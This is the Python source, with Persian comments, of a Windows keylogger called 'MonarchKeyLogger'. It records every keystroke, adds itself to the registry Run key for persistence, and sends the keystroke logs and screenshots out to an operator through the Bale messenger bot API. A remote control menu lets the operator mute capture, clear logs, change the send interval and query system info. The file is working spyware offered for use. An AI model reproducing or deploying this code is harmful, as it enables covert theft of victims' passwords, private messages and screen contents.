import os, sys, time, json, ctypes, threading, logging
from pynput import keyboard
import requests, winreg as reg
import mss

# --- تنظیمات مستقیم ---
BALE_TOKEN = ""  # <-- توکن ربات بله
CHAT_ID = ""       # <-- شناسه چت یا کانال

LOG_FILE = "keylog.txt"
STATS_FILE = "stats.json"
FLAG_FILE = "boot_flag.tmp"
APP_NAME = "MonarchKeyLogger"

logging.basicConfig(filename='error.log', level=logging.ERROR)
user32 = ctypes.windll.user32

# --- توابع کیبورد (دقیقاً بر اساس keyboards.py شما) ---
def inline(rows: list[list[tuple[str, str]]]) -> dict:
    """ساخت کیبورد شیشه‌ای استاندارد"""
    keyboard_list = [[{"text": label, "callback_data": data} for label, data in row] for row in rows]
    return {"inline_keyboard": keyboard_list}

class SecureKeyLogger:
    def __init__(self):
        self.current_log = ""
        self.lock = threading.Lock()
        self.listener = None
        self.send_interval = 30  # پیش‌فرض دقیقه
        self.is_muted = False
        self.waiting_for_time_input = False
        
        if BALE_TOKEN == "YOUR_BOT_TOKEN_HERE" or CHAT_ID == "YOUR_CHAT_ID_HERE":
            print("❌ خطا: لطفاً توکن و Chat ID را در ابتدای کد وارد کنید.")
            input("Press Enter to exit...")
            sys.exit(1)

        self.add_to_startup()
        self.stats = self.load_stats()
        self.check_system_reboot()
        self.update_stats("boots")
        
        print(f"✅ System Ready. Interval: {self.send_interval // 60} mins")

    # ================== مدیریت Startup ==================
    def add_to_startup(self):
        try:
            exe_path = os.path.abspath(sys.argv[0])
            if exe_path.endswith('.py'):
                exe_path = f'"{sys.executable}" "{exe_path}"'
            
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_ALL_ACCESS)
            
            try:
                reg.QueryValueEx(key, APP_NAME)
            except FileNotFoundError:
                reg.SetValueEx(key, APP_NAME, 0, reg.REG_SZ, exe_path)
                print(f"✅ Added to Startup: {APP_NAME}")
            reg.CloseKey(key)
        except Exception as e:
            logging.error(f"Startup Error: {e}")

    # ================== شنود کیبورد ==================
    def get_char_from_key_press(self, key):
        try:
            hWnd = user32.GetForegroundWindow()
            hkl = user32.GetKeyboardLayout(user32.GetWindowThreadProcessId(hWnd, 0))
            vk = key.vk if hasattr(key, 'vk') else key.value.vk
            scan_code = user32.MapVirtualKeyExW(vk, 0, hkl)
            
            buf = ctypes.create_unicode_buffer(8)
            state = (ctypes.c_byte * 256)()
            user32.GetKeyboardState(ctypes.byref(state))
            
            result = user32.ToUnicodeEx(vk, scan_code, ctypes.byref(state), buf, 8, 0, hkl)
            return buf.value if result > 0 else ''
        except: return ''

    def on_press(self, key):
        if self.is_muted: return
        try:
            if isinstance(key, keyboard.KeyCode):
                char = self.get_char_from_key_press(key)
                if char: self.add_to_log(char)
            elif key == keyboard.Key.space: self.add_to_log(' ')
            elif key == keyboard.Key.enter: self.add_to_log('\n')
            elif key == keyboard.Key.tab: self.add_to_log('\t')
            elif key == keyboard.Key.backspace:
                with self.lock:
                    if self.current_log: self.current_log = self.current_log[:-1]
        except: pass

    def add_to_log(self, text):
        with self.lock:
            self.current_log += text
            with open(LOG_FILE, 'a', encoding='utf-8') as f: f.write(text)

    # ==================قابلیت‌ها ==================
    def take_screenshot(self):
        try:
            with mss.mss() as sct:
                filename = "screenshot.png"
                sct.shot(output=filename)
                with open(filename, 'rb') as f:
                    requests.post(
                        f"https://tapi.bale.ai/bot{BALE_TOKEN}/sendPhoto",
                        files={'photo': f},
                        data={'chat_id': CHAT_ID},
                        timeout=10
                    )
                if os.path.exists(filename): os.remove(filename)
                return True
        except: return False

    # ================== ارتباط با بله ==================
    def bale_request(self, method, data=None, files=None):
        url = f"https://tapi.bale.ai/bot{BALE_TOKEN}/{method}"
        try:
            resp = requests.post(url, json=data, files=files, timeout=10)
            # لاگ کردن پاسخ برای دیباگ
            if resp.status_code != 200:
                print(f"[API ERROR] {method}: {resp.text}")
            return resp.json() if resp.status_code == 200 else None
        except Exception as e:
            print(f"[REQUEST ERROR] {e}")
            return None

    def send_keyboard_menu(self):
        """ساخت منو بر اساس ساختار keyboards.py"""
        mute_label = "🔊 فعال‌سازی شنود" if self.is_muted else "🔇 غیرفعال‌سازی شنود"
        current_mins = self.send_interval // 60
        
        
        rows = [
            [("📸 گرفتن اسکرین‌شات", "act:screenshot"), ("📤 ارسال فوری لاگ", "act:flush")],
            [(mute_label, "act:mute"), ("🗑 پاکسازی لاگ‌ها", "act:clear")],
            [(f"⏱ تنظیم زمان (فعلاً: {current_mins} دقیقه)", "act:settime")],
            [("ℹ️ وضعیت سیستم", "act:info")]
        ]
        
        # استفاده از تابع inline برای ساخت ساختار صحیح
        keyboard_markup = inline(rows)
        
        # ارسال پیام
        res = self.bale_request("sendMessage", {
            "chat_id": CHAT_ID,
            "text": "🛡️ *پنل مدیریت KeyLogger*\nلطفاً گزینه مورد نظر را انتخاب کنید:",
            "parse_mode": "Markdown",
            "reply_markup": keyboard_markup  # <-- اینجا دیگر json.dumps نمی‌خواهیم چون requests خودش انجام می‌دهد
        })
        
        if not res:
            print("[BOT] ❌ Failed to send menu. Check Token/ChatID.")

    def handle_callback(self, callback_query):
        data = callback_query["data"]
        cid = callback_query["id"]
        
        # --- لاگ در کنسول (برای دیباگ) ---
        print(f"[BOT] 🖱️ Clicked: {data}")

        # پاسخ فوری برای رفع حالت لودینگ دکمه
        self.bale_request("answerCallbackQuery", {"callback_query_id": cid, "text": "✅ دریافت شد"})

        if data == "act:screenshot":
            if self.take_screenshot():
                self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "✅ اسکرین‌شات ارسال شد."})
                print("[BOT] 📸 Screenshot Sent")
            else:
                self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "❌ خطا در اسکرین‌شات."})
                
        elif data == "act:mute":
            self.is_muted = not self.is_muted
            status = "🔇 شنود غیرفعال شد" if self.is_muted else "🔊 شنود فعال شد"
            self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": status})
            print(f"[BOT] 🔇 Mute: {self.is_muted}")
            self.send_keyboard_menu() # رفرش منو
            
        elif data == "act:clear":
            if os.path.exists(LOG_FILE): os.remove(LOG_FILE)
            with self.lock: self.current_log = ""
            self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "🗑 لاگ‌ها پاک شدند."})
            print("[BOT] 🗑 Cleared")
            
        elif data == "act:settime":
            self.waiting_for_time_input = True
            self.bale_request("sendMessage", {
                "chat_id": CHAT_ID, 
                "text": "⏱ لطفاً تعداد *دقیقه* را به صورت عدد ارسال کنید:\n(مثلاً: 1)"
            })
            print("[BOT] ⏱ Waiting for time...")
            
        elif data == "act:flush":
            self.send_log(force=True)
            self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "📤 لاگ‌ها فوراً ارسال شدند."})
            print("[BOT] 📤 Flushed")
            
        elif data == "act:info":
            info = f"🖥️ *System Info:*\nBoots: `{self.stats['boots']}`\nRestarts: `{self.stats['restarts']}`\nLogs Sent: `{self.stats['logs_sent']}`\nInterval: `{self.send_interval // 60} mins`\nStatus: `{'MUTED 🔇' if self.is_muted else 'ACTIVE 🔊'}`"
            self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": info, "parse_mode": "Markdown"})
            print("[BOT] ℹ️ Info Sent")

    def handle_text_message(self, message):
        """پردازش پیام متنی برای تنظیم زمان"""
        text = message.get("text", "").strip()
        
        if self.waiting_for_time_input:
            try:
                minutes = int(text)
                if minutes > 0:
                    self.send_interval = minutes * 60
                    self.waiting_for_time_input = False
                    
                    # پیام تاییدیه واضح
                    self.bale_request("sendMessage", {
                        "chat_id": CHAT_ID, 
                        "text": f"✅ زمان ارسال با موفقیت به *{minutes} دقیقه* تغییر کرد.\nاز الان به بعد هر {minutes} دقیقه یک بار گزارش ارسال می‌شود."
                    })
                    print(f"[BOT] ⏱ Interval Updated: {minutes} mins")
                    
                    # رفرش منو برای نمایش زمان جدید
                    self.send_keyboard_menu()
                else:
                    self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "❌ عدد باید بزرگتر از صفر باشد."})
            except ValueError:
                self.bale_request("sendMessage", {"chat_id": CHAT_ID, "text": "❌ لطفاً فقط عدد ارسال کنید."})

    def send_log(self, force=False):
        if not os.path.exists(LOG_FILE) or os.stat(LOG_FILE).st_size == 0: return
        
        try:
            with open(LOG_FILE, 'r', encoding='utf-8') as f:
                content = f.read()
            
            # ارسال هوشمند (متن vs فایل)
            if len(content) < 4000 and not force:
                self.bale_request("sendMessage", {
                    "chat_id": CHAT_ID,
                    "text": f"📝 *گزارش متنی:*\n```\n{content}\n```",
                    "parse_mode": "Markdown"
                })
                os.remove(LOG_FILE)
                with self.lock: self.current_log = ""
                self.update_stats("logs_sent")
                print(f"[BOT] 📝 Text Log Sent ({len(content)} chars)")
            else:
                with open(LOG_FILE, 'rb') as f:
                    resp = requests.post(
                        f"https://tapi.bale.ai/bot{BALE_TOKEN}/sendDocument",
                        files={'document': f}, 
                        data={'chat_id': CHAT_ID}, 
                        timeout=10
                    )
                    if resp.status_code == 200:
                        os.remove(LOG_FILE)
                        with self.lock: self.current_log = ""
                        self.update_stats("logs_sent")
                        print("[BOT] 📄 File Log Sent")
        except Exception as e:
            logging.error(f"Send Log Error: {e}")

    # ================== آمار و سیستم ==================
    def load_stats(self):
        if os.path.exists(STATS_FILE):
            try:
                with open(STATS_FILE, 'r') as f: return json.load(f)
            except: pass
        return {"boots": 0, "restarts": 0, "logs_sent": 0}

    def save_stats(self):
        with open(STATS_FILE, 'w') as f: json.dump(self.stats, f)

    def update_stats(self, key_type):
        if key_type == "boots": self.stats["boots"] += 1
        elif key_type == "restarts": self.stats["restarts"] += 1
        elif key_type == "logs_sent": self.stats["logs_sent"] += 1
        self.save_stats()

    def check_system_reboot(self):
        if not os.path.exists(FLAG_FILE):
            with open(FLAG_FILE, "w") as f: f.write("boot")
        else:
            with open(FLAG_FILE, "w") as f: f.write("restarted")
            self.update_stats("restarts")

    # ================== حلقه اصلی ==================
    def start_scheduler(self):
        while True:
            # استفاده از متغیر داخلی برای اینکه اگر زمان عوض شد، فوراً اعمال شود
            current_sleep = self.send_interval
            time.sleep(current_sleep)
            self.send_log()

    def start_poller(self):
        offset = 0
        while True:
            try:
                updates = self.bale_request("getUpdates", {"offset": offset, "timeout": 30})
                if updates and "result" in updates:
                    for u in updates["result"]:
                        offset = u["update_id"] + 1
                        
                        if "callback_query" in u:
                            self.handle_callback(u["callback_query"])
                        
                        elif "message" in u and "text" in u["message"]:
                            if str(u["message"]["chat"]["id"]) == str(CHAT_ID):
                                self.handle_text_message(u["message"])
                                
            except Exception as e:
                time.sleep(5)

    def start(self):
        threading.Thread(target=self.start_poller, daemon=True).start()
        threading.Thread(target=self.start_scheduler, daemon=True).start()
        
        # ارسال منو اولیه با کمی تاخیر
        threading.Timer(3, self.send_keyboard_menu).start()
        
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()

if __name__ == "__main__":
    print("🔐 Secure KeyLogger Started...")
    logger = SecureKeyLogger()
    try:
        logger.start()
    except KeyboardInterrupt:
        print("Stopped.")